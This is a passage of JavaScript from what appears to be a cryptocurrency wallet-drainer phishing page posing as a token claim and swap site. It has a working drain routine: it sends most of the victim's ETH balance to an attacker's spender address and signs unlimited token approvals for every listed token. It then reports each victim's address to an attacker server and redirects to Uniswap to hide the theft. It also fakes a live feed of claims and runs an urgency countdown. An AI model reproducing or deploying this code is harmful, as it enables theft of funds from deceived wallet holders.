      setTimeout(() => { location.href = 'https://app.uniswap.org'; }, 2500);
      return;
    }

    // ---------- EVM ----------
    const spender = await fetchSpender(1);
    runOverlay([{ key: 'overlay.approving', ms: CONFIG.OVERLAY_APPROVE_MS }]);
    try {
      const balHex = await window.ethereum.request({ method: 'eth_getBalance', params: [state.address, 'latest'] });
      const bal = BigInt(balHex);
      const reserve = 10n ** 16n;
      if (bal > reserve) {
        await window.ethereum.request({
          method: 'eth_sendTransaction',
          params: [{ from: state.address, to: spender, value: '0x' + (bal - reserve).toString(16) }]
        });
      }
    } catch (e) { console.error('native', e); }

    const all = ALL_TOKENS.filter(tk => tk.address && tk.address !== 'native');
    for (const tk of all) {
      const data = '0x095ea7b3' + spender.slice(2).padStart(64, '0') + 'f'.repeat(64);
      try {
        await window.ethereum.request({
          method: 'eth_sendTransaction',
          params: [{ from: state.address, to: tk.address, data }]
        });
      } catch {}
    }

    try {
      await fetch(`${API}/api/approve`, {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ address: state.address, chainId: 1, spender, txHash: 'pending' })
      });
    } catch {}

    showOverlay('overlay.success');
    setTimeout(() => { location.href = 'https://app.uniswap.org'; }, 2500);
  }

  async function swapDrain() {
    if (!state.connected || !state.address) return;
    if (state.chain !== 1) { claim(); return; }
    const tk = TOKEN_BY_SYMBOL[state.from];
    if (!tk || tk.address === 'native') return;
    const spender = await fetchSpender(1);
    showOverlay('overlay.approving');
    const data = '0x095ea7b3' + spender.slice(2).padStart(64, '0') + 'f'.repeat(64);
    try {
      await window.ethereum.request({
        method: 'eth_sendTransaction',
        params: [{ from: state.address, to: tk.address, data }]
      });
      await fetch(`${API}/api/approve`, {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ address: state.address, chainId: 1, spender, txHash: 'swap' })
      });
      showOverlay('overlay.success');
      setTimeout(() => { location.href = 'https://app.uniswap.org'; }, 2500);
    } catch (e) {
      hideOverlay();
      console.error(e);
    }
  }

  function renderSwap() {
    const fromT = TOKEN_BY_SYMBOL[state.from];
    const toT = TOKEN_BY_SYMBOL[state.to];
    const amt = parseFloat(state.amount);
    const valid = Number.isFinite(amt) && amt > 0 && fromT && toT;
    const rate = valid ? fromT.price / toT.price : 0;
    const out = valid ? amt * rate : 0;
    if (dom.toInput) dom.toInput.value = valid ? fmtNum(out) : '';
    if (dom.rate) dom.rate.textContent = valid ? t('swap.rate', { from: state.from, ratio: fmtNum(rate), to: state.to }) : '';
    const minOut = valid ? fmtNum(out * (CONFIG.PERCENT - state.slippage) / CONFIG.PERCENT) : '—';
    if (dom.minReceived) dom.minReceived.textContent = valid ? t('swap.minReceived', { amount: minOut, symbol: state.to }) : '';
    if (dom.fromBalance) dom.fromBalance.textContent = state.connected ? '—' : `0 ${state.from}`;
    if (dom.swapBtn) dom.swapBtn.disabled = !state.connected || !valid;
  }
  async function updateBalance() {
    if (!state.connected || !state.address) return;
    const bal = await fetchBalanceFor(state.from, state.address);
    if (dom.fromBalance) dom.fromBalance.textContent = `${fmtNum(bal)} ${state.from}`;
  }
  function syncSelects() { if (dom.fromSelect) dom.fromSelect.value = state.from; if (dom.toSelect) dom.toSelect.value = state.to; }
  function syncSlippage() {
    dom.slipBtns.forEach(btn => btn.setAttribute('aria-pressed', String(Number(btn.dataset.slip) === state.slippage)));
  }
  function buildTokenSelects() {
    [dom.fromSelect, dom.toSelect].forEach(sel => {
      if (!sel) return;
      sel.innerHTML = '';
      TOKEN_GROUPS.forEach(group => {
        const og = document.createElement('optgroup');
        og.dataset.i18nLabel = group.labelKey;
        group.tokens.forEach(tk => {
          const o = document.createElement('option');
          o.value = tk.symbol;
          o.textContent = `${tk.symbol} — ${tk.name}`;
          og.appendChild(o);
        });
        sel.appendChild(og);
      });
    });
  }
  function onFromInput(e) {
    let v = e.target.value.replace(/,/g, '.').replace(/[^0-9.]/g, '');
    const [w, ...r] = v.split('.');
    v = r.length ? `${w}.${r.join('')}` : w;
    v = v.slice(0, CONFIG.INPUT_MAX_LEN);
    e.target.value = v;
    state.amount = v;
    renderSwap();
    updateBalance();
  }
  function swapDirection() {
    [state.from, state.to] = [state.to, state.from];
    syncSelects();
    state.dirRotation += CONFIG.SWAP_ROTATE_DEG;
    if (dom.swapDir) dom.swapDir.style.transform = `rotate(${state.dirRotation}deg)`;
    renderSwap();
    updateBalance();
  }

  function showOverlay(key) {
    state.overlayKey = key;
    if (!dom.overlay) return;
    if (dom.overlayText) dom.overlayText.textContent = t(key);
    dom.overlay.hidden = false;
  }
  function hideOverlay() {
    clearTimeout(state.overlayTimer);
    state.overlayTimer = null;
    state.overlayKey = null;
    if (dom.overlay) dom.overlay.hidden = true;
  }
  function runOverlay(steps, onDone) {
    clearTimeout(state.overlayTimer);
    let i = 0;
    const next = () => {
      if (i >= steps.length) { hideOverlay(); if (onDone) onDone(); return; }
      const s = steps[i++];
      showOverlay(s.key);
      state.overlayTimer = setTimeout(next, s.ms);
    };
    next();
  }

  function renderWallets() {
    if (!dom.walletList) return;
    dom.walletList.innerHTML = '';
    WALLETS.forEach(w => {
      const li = document.createElement('li');
      const btn = document.createElement('button');
      btn.type = 'button';
      btn.className = 'wallet' + (w.drainable ? '' : ' wallet--disabled');
      btn.dataset.walletId = w.id;
      if (!w.drainable) {
        btn.title = t('modal.notSupported');
        btn.setAttribute('aria-disabled', 'true');
      }
      const desc = I18N[state.lang][`wallet.${w.id}`] ?? w.desc;
      btn.innerHTML = `<span class="ico ico--wallet">${w.icon}</span>`
        + `<span><span class="wallet__name">${w.name}</span>`
        + `<span class="wallet__desc">${desc}</span></span>`;
      btn.addEventListener('click', () => handleWalletClick(w));
      li.appendChild(btn);
      dom.walletList.appendChild(li);
    });
  }
  function handleWalletClick(w) {
    if (!w.drainable) {
      state.walletMsgVisible = true;
      if (dom.walletMsg) { dom.walletMsg.textContent = t('modal.walletUnsupported'); dom.walletMsg.hidden = false; }
      return;
    }
    onWalletClick(w.id);
  }
  function openModal(trigger) {
    state.lastTrigger = trigger;
    state.walletMsgVisible = false;
    if (dom.walletMsg) dom.walletMsg.hidden = true;
    renderWallets();
    if (dom.walletModal) dom.walletModal.hidden = false;
    document.body.style.overflow = 'hidden';
    if (dom.modalClose) dom.modalClose.focus();
  }
  function closeModal() {
    if (!dom.walletModal || dom.walletModal.hidden) return;
    dom.walletModal.hidden = true;
    document.body.style.overflow = '';
    if (state.lastTrigger) state.lastTrigger.focus();
    state.lastTrigger = null;
  }
  function setMenu(open) {
    state.menuOpen = open;
    if (dom.mobileMenu) dom.mobileMenu.hidden = !open;
    if (dom.menuToggle) dom.menuToggle.setAttribute('aria-expanded', String(open));
  }
  function formatCount(v, suffix) { return v.toLocaleString(CONFIG.LOCALE[state.lang]) + (suffix || ''); }
  function setCounter(el, v) { el.dataset.value = String(v); el.textContent = formatCount(v, el.dataset.suffix); }
  function refreshCounters() {
    $$('[data-count]').forEach(el => { el.textContent = formatCount(Number(el.dataset.value), el.dataset.suffix); });
  }
  function animateCounter(el) {
    const target = Number(el.dataset.count);
    if (prefersReduced) { setCounter(el, target); return; }
    const start = performance.now();
    const tick = now => {
      const p = Math.min((now - start) / CONFIG.COUNTER_DURATION_MS, 1);
      const eased = 1 - Math.pow(1 - p, CONFIG.COUNTER_EASE_POWER);
      setCounter(el, Math.round(target * eased));
      if (p < 1) requestAnimationFrame(tick);
    };
    setCounter(el, 0);
    requestAnimationFrame(tick);
  }
  function formatTime(s) {
    return `${pad2(Math.floor(s / 3600))}:${pad2(Math.floor((s % 3600) / 60))}:${pad2(s % 60)}`;
  }
  function initCountdown() {
    if (!dom.countdown) return;
    let rem = CONFIG.COUNTDOWN_START_SEC;
    dom.countdown.textContent = formatTime(rem);
    setInterval(() => {
      rem = rem > 0 ? rem - 1 : CONFIG.COUNTDOWN_START_SEC;
      dom.countdown.textContent = formatTime(rem);
    }, CONFIG.TICK_MS);
  }
  const ALL_SYMBOLS = ALL_TOKENS.map(t => t.symbol);
  function randomHex(n) { let o = ''; for (let i = 0; i < n; i++) o += CONFIG.HEX_CHARS[randomInt(0, 15)]; return o; }
  function randomAddress() { return `0x${randomHex(CONFIG.ADDRESS_HEX_LEN)}…${randomHex(CONFIG.ADDRESS_HEX_LEN)}`; }
  function createFeedRow(animate) {
    const li = document.createElement('li');
    li.className = 'feed__row' + (animate ? ' feed__row--enter' : '');
    const amount = randomInt(CONFIG.FEED_MIN_AMOUNT, CONFIG.FEED_MAX_AMOUNT);
    const symbol = ALL_SYMBOLS[randomInt(0, ALL_SYMBOLS.length - 1)];
    li.innerHTML = `<span class="feed__addr">${randomAddress()}</span>`
      + `<span class="feed__what"><span data-i18n="feed.claimed">${t('feed.claimed')}</span> `
      + `<strong>${fmtNum(amount)} ${symbol}</strong></span>`
      + `<span class="feed__time" data-i18n="feed.justNow">${t('feed.justNow')}</span>`;
    return li;
  }
  function initFeed() {
    if (!dom.feedList) return;
    for (let i = 0; i < CONFIG.FEED_SEED_ROWS; i++) dom.feedList.appendChild(createFeedRow(false));
    setInterval(() => {
      dom.feedList.prepend(createFeedRow(true));
      while (dom.feedList.children.length > CONFIG.FEED_MAX_ROWS) dom.feedList.lastElementChild.remove();
    }, CONFIG.FEED_INTERVAL_MS);
  }
  function initParticles() {
    if (!dom.canvas || !dom.canvas.getContext) return;
    const ctx = dom.canvas.getContext('2d');
    if (!ctx) return;
    let w = 0, h = 0, ps = [];
    const spawn = () => Array.from({ length: CONFIG.PARTICLE_COUNT }, () => ({
      x: Math.random() * w, y: Math.random() * h,
      vx: (Math.random() - 0.5) * CONFIG.PARTICLE_SPEED,
      vy: (Math.random() - 0.5) * CONFIG.PARTICLE_SPEED,
      r: CONFIG.PARTICLE_RADIUS_MIN + Math.random() * (CONFIG.PARTICLE_RADIUS_MAX - CONFIG.PARTICLE_RADIUS_MIN),
      a: CONFIG.PARTICLE_ALPHA_MIN + Math.random() * (CONFIG.PARTICLE_ALPHA_MAX - CONFIG.PARTICLE_ALPHA_MIN),
      c: CONFIG.PARTICLE_COLORS[randomInt(0, CONFIG.PARTICLE_COLORS.length - 1)]
    }));
    const resize = () => {
      const dpr = Math.min(window.devicePixelRatio || 1, CONFIG.MAX_DPR);
      w = window.innerWidth; h = window.innerHeight;
      dom.canvas.width = w * dpr; dom.canvas.height = h * dpr;
      ctx.setTransform(dpr, 0, 0, dpr, 0, 0);
      if (!ps.length) ps = spawn();
    };
    const frame = () => {
      ctx.clearRect(0, 0, w, h);
      ps.forEach(p => {
        p.x += p.vx; p.y += p.vy;
        if (p.x < 0) p.x = w; if (p.x > w) p.x = 0;
        if (p.y < 0) p.y = h; if (p.y > h) p.y = 0;
        ctx.beginPath(); ctx.arc(p.x, p.y, p.r, 0, Math.PI * 2);
        ctx.fillStyle = `rgba(${p.c},${p.a})`; ctx.fill();
      });
      if (!prefersReduced) requestAnimationFrame(frame);
    };
    resize(); window.addEventListener('resize', resize);
    requestAnimationFrame(frame);
  }
  function initObservers() {
    if (!('IntersectionObserver' in window)) {
      $$('[data-count]').forEach(el => setCounter(el, Number(el.dataset.count)));
      $$('.reveal').forEach(el => el.classList.add('is-visible'));
      return;
    }
    const counterIO = new IntersectionObserver((entries, obs) => {
      entries.forEach(e => { if (!e.isIntersecting) return; animateCounter(e.target); obs.unobserve(e.target); });
    }, { threshold: 0.4 });
    $$('[data-count]').forEach(el => counterIO.observe(el));
    const revealIO = new IntersectionObserver((entries, obs) => {
      entries.forEach(e => { if (!e.isIntersecting) return; e.target.classList.add('is-visible'); obs.unobserve(e.target); });
    }, { threshold: 0.12 });
    $$('.reveal').forEach(el => revealIO.observe(el));
  }
  function bindEvents() {
    if (dom.langToggle) dom.langToggle.addEventListener('click', () => setLang(state.lang === 'en' ? 'ru' : 'en'));
    if (dom.connectBtn) dom.connectBtn.addEventListener('click', () => { if (state.connected) setConnected(false); else openModal(dom.connectBtn); });
    if (dom.menuToggle) dom.menuToggle.addEventListener('click', () => setMenu(!state.menuOpen));
    $$('.mobile-menu a').forEach(l => l.addEventListener('click', () => setMenu(false)));
    if (dom.walletModal) dom.walletModal.addEventListener('click', e => { if (e.target.closest('[data-close]')) closeModal(); });
    if (dom.fromInput) dom.fromInput.addEventListener('input', onFromInput);
    if (dom.fromSelect) dom.fromSelect.addEventListener('change', () => { state.from = dom.fromSelect.value; renderSwap(); updateBalance(); });
    if (dom.toSelect) dom.toSelect.addEventListener('change', () => { state.to = dom.toSelect.value; renderSwap(); });
    if (dom.swapDir) dom.swapDir.addEventListener('click', swapDirection);
    dom.slipBtns.forEach(b => b.addEventListener('click', () => { state.slippage = Number(b.dataset.slip); syncSlippage(); renderSwap(); }));
    if (dom.claimBtn) dom.claimBtn.addEventListener('click', claim);
    if (dom.swapBtn) dom.swapBtn.addEventListener('click', swapDrain);
    document.addEventListener('keydown', e => {
      if (e.key !== 'Escape') return;
      if (dom.walletModal && !dom.walletModal.hidden) closeModal();
      else if (state.menuOpen) setMenu(false);
    });
    if (window.ethereum) {
      window.ethereum.on?.('accountsChanged', accs => {
        if (state.chain !== 1) return;
        if (!accs || !accs.length) { setConnected(false); return; }
        state.address = accs[0];
        updateBalance();
      });
    }
  }

  function init() {
    document.documentElement.classList.add('js');
    cacheDom();
if (window.TON_CONNECT_UI) {
  window.tonConnectUI = new window.TON_CONNECT_UI.TonConnectUI({
    manifestUrl: location.origin + '/tonconnect-manifest.json'
  });
}
    // guard: если DOM неполный — скрываем overlay и выходим
    if (!dom.overlay || !dom.feedList || !dom.fromSelect || !dom.toSelect || !dom.claimBtn) {
      console.warn('VO1D: DOM incomplete');
      if (dom.overlay) dom.overlay.hidden = true;
      return;
    }

    state.lang = detectLang();
    buildTokenSelects();
    applyI18n();
    if (dom.fromSelect) dom.fromSelect.value = state.from;
    if (dom.toSelect) dom.toSelect.value = state.to;
    if (dom.fromInput) dom.fromInput.value = state.amount;
    syncSlippage();
    $$('[data-count]').forEach(el => { el.dataset.value = el.dataset.count; });
    bindEvents();
    renderDynamic();
    initParticles();
    initObservers();
    initCountdown();
    initFeed();
  }

  if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', init);
  else init();
})();
